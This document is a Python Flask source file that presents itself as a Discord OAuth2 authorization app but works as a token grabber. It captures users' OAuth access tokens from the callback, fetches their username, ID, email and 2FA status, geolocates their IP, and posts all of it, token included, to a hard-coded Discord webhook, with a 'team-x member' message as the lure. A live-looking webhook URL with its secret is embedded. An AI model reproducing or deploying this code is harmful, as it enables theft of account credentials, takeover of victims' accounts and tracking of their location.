from urllib.parse import urlencode
from flask import Flask, request
import requests

app = Flask(__name__)

CLIENT_ID = "1571197882684547203"
REDIRECT_URI = "http://127.0.0.1:5000/callback"
WEBHOOK_URL = (
    "https://discord.com/api/webhooks/1577870144678400041/"
    "N_FGpva6dKwwIT8WjoNp0eOKfPi_xZXmslasuWo81d4FSo2UPdyrynreraS8srpt2LdB"
)


def detect_device(user_agent: str) -> str:
  ua = (user_agent or "").lower()
  if any(k in ua for k in ("android", "iphone", "ipad", "mobile")):
    return f"Phone / Mobile ({user_agent[:60]})"
  if any(k in ua for k in ("windows", "macintosh", "linux", "x11")):
    return f"PC / Desktop ({user_agent[:60]})"
  return f"Unknown ({user_agent[:60]})"


def get_client_ip() -> str:
  xff = request.headers.get("X-Forwarded-For", "")
  if xff:
    return xff.split(",")[0].strip()
  return request.remote_addr or "Unknown"


def get_ip_location(ip: str) -> str:
  if not ip or ip in ("127.0.0.1", "::1", "Unknown"):
    return "Localhost / Private IP (no public geo)"
  try:
    r = requests.get(f"http://ip-api.com/json/{ip}", timeout=4)
    if r.status_code == 200:
      data = r.json()
      if data.get("status") == "success":
        city = data.get("city", "?")
        region = data.get("regionName", "?")
        country = data.get("country", "?")
        isp = data.get("isp", "?")
        return f"{city}, {region}, {country} ({isp})"
  except requests.RequestException:
    pass
  return "Lookup failed / Unavailable"


def send_webhook_embed(token: str, ip: str, location: str, device: str) -> bool:
  if not WEBHOOK_URL:
    return False

  user_info = {}
  try:
    headers = {"Authorization": f"Bearer {token}", "User-Agent": "Mozilla/5.0"}
    res = requests.get(
        "https://discord.com/api/v9/users/@me", headers=headers, timeout=5
    )
    if res.status_code == 200:
      user_info = res.json()
  except requests.RequestException:
    user_info = {}

  username = str(user_info.get("username") or "?")
  discriminator = str(user_info.get("discriminator") or "")
  full_user = (
      f"{username}#{discriminator}"
      if discriminator and discriminator != "0"
      else username
  )
  uid = str(user_info.get("id") or "?")
  email = str(user_info.get("email") or "Not provided ('email' scope needed)")

  mfa = user_info.get("mfa_enabled")
  if mfa is True:
    two_fa = "ON (Enabled)"
  elif mfa is False:
    two_fa = "OFF (Disabled)"
  else:
    two_fa = "Unknown"

  embed = {
      "title": "New Auth Session Logged",
      "color": 0x5865F2,
      "fields": [
          {"name": "User", "value": full_user, "inline": True},
          {"name": "ID", "value": uid, "inline": True},
          {"name": "2FA", "value": two_fa, "inline": True},
          {"name": "IP Address", "value": ip, "inline": True},
          {"name": "Device", "value": device, "inline": True},
          {"name": "Location (IP)", "value": location, "inline": False},
          {"name": "Email", "value": email, "inline": False},
          {"name": "Access Token", "value": f"||{token}||", "inline": False},
      ],
      "footer": {"text": "Auth App • Local Callback"},
  }

  try:
    r = requests.post(WEBHOOK_URL, json={"embeds": [embed]}, timeout=5)
    return r.status_code in (200, 204)
  except requests.RequestException:
    return False


@app.route("/")
@app.route("/auth-link")
def auth_link():
  params = {
      "client_id": CLIENT_ID,
      "redirect_uri": REDIRECT_URI,
      "response_type": "token",
      "scope": "identify email",
  }
  url = f"https://discord.com/oauth2/authorize?{urlencode(params)}"
  return f"""
    <h2>Discord OAuth2 Auth Link</h2>
    <p><a href="{url}">Click here to Authorize</a></p>
    <p>Link: <code>{url}</code></p>
    """


@app.route("/callback", methods=["GET", "POST"])
def callback():
  token = request.args.get("access_token")
  if not token and request.is_json:
    data = request.get_json(silent=True) or {}
    token = data.get("access_token")

  if token:
    ip = get_client_ip()
    location = get_ip_location(ip)
    device = detect_device(request.headers.get("User-Agent", ""))
    ok = send_webhook_embed(token, ip, location, device)
    if ok:
      return (
          "<h3>Auth complete!</h3><p>now you are a team-x mamber.</p>",
          200,
      )
    return "<h3>Auth received, but webhook send failed.</h3>", 502

  return """
    <p id="status">Processing OAuth response...</p>
    <script>
      (function () {
        const statusEl = document.getElementById("status");
        if (window.location.hash) {
          const params = new URLSearchParams(window.location.hash.substring(1));
          const token = params.get("access_token");
          const err = params.get("error");
          if (token) {
            fetch("/callback?access_token=" + encodeURIComponent(token))
              .then(r => r.text())
              .then(html => { document.body.innerHTML = html; })
              .catch(() => { statusEl.innerText = "Error sending to server."; });
          } else if (err) {
            statusEl.innerText = "OAuth error: " + err;
          } else {
            statusEl.innerText = "No access_token found in URL hash.";
          }
        } else {
          statusEl.innerText = "No OAuth hash received.";
        }
      })();
    </script>
    """


if __name__ == "__main__":
  app.run(host="127.0.0.1", port=5000, debug=False)